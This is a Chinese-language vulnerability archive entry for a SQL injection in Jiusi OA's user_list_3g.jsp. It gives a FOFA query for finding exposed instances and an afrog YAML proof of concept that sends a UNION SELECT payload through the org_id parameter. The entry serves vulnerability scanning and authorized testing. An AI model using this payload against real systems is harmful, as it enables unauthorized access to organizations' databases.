---
title: 'jiusi-oa-userlist3g-sqli: 九思OA软件user_list_3g.jsp存在SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 九思
product: 九思OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jiusi-oa-userlist3g-sqli.yaml
biupoc_url: https://poc.biu.life/ti/uit5wxpWwiwf-Z0YFBX0DPLNnyD5ymHUqHWaWCGzOjrhaCrP-MHnDcloc4gW4q8NuQyP3HriP9XGJeVYBt07zRImJD_kHsdAQ_kgvswjv7Tl11plKx9fgKuCCn36
references:
- https://cn-sec.com/archives/2529836.html
- https://www.ddpoc.com/DVB-2024-6107.html
- https://github.com/y1hub/poc_exp/tree/main/20240304%E4%B9%9D%E6%80%9DOA%E8%BD%AF%E4%BB%B6user_list_3g.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
- https://github.com/szjr123/JiusiOAExploitTool
- https://blog.csdn.net/idhalashao/article/details/143893436
---

# jiusi-oa-userlist3g-sqli: 九思OA软件user_list_3g.jsp存在SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uit5wxpWwiwf-Z0YFBX0DPLNnyD5ymHUqHWaWCGzOjrhaCrP-MHnDcloc4gW4q8NuQyP3HriP9XGJeVYBt07zRImJD_kHsdAQ_kgvswjv7Tl11plKx9fgKuCCn36) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：九思OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

九思软件为中国高端OA系统知名品牌，九思OA软件user_list_3g.jsp存在SQL注入漏洞fofa: app="九思软件-OA"

## PoC

```yaml
id: jiusi-oa-userlist3g-sqli

info:
  name: 九思OA软件user_list_3g.jsp存在SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    九思软件为中国高端OA系统知名品牌，九思OA软件user_list_3g.jsp存在SQL注入漏洞
    fofa: app="九思软件-OA"
  reference:
    - https://mp.weixin.qq.com/s/25ZwNEmcLbsmqANVWJPPmw
  tags: jiusi,oa,sqli
  created: 2024/02/28

set:
  randInt: randomInt(100000, 999999)
rules:
  r0:
    request:
      method: GET
      path: /jsoa/wap2/personalMessage/user_list_3g.jsp?userIds=1&userNames=1&content=1&org_id=1%20union/**/select/**/1,md5({{randInt}})%20%23
    expression: response.status == 200 && response.body.bcontains(bytes(md5(string(randInt))))
expression: r0()
```

独立文件：[`pocs/2025/2025_jiusi-oa-userlist3g-sqli-九思oa软件user-list-3g-jsp存在sql注入.yaml`](../../pocs/2025/2025_jiusi-oa-userlist3g-sqli-九思oa软件user-list-3g-jsp存在sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jiusi-oa-userlist3g-sqli.yaml
- https://cn-sec.com/archives/2529836.html
- https://www.ddpoc.com/DVB-2024-6107.html
- https://github.com/y1hub/poc_exp/tree/main/20240304%E4%B9%9D%E6%80%9DOA%E8%BD%AF%E4%BB%B6user_list_3g.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E
- https://github.com/szjr123/JiusiOAExploitTool
- https://blog.csdn.net/idhalashao/article/details/143893436
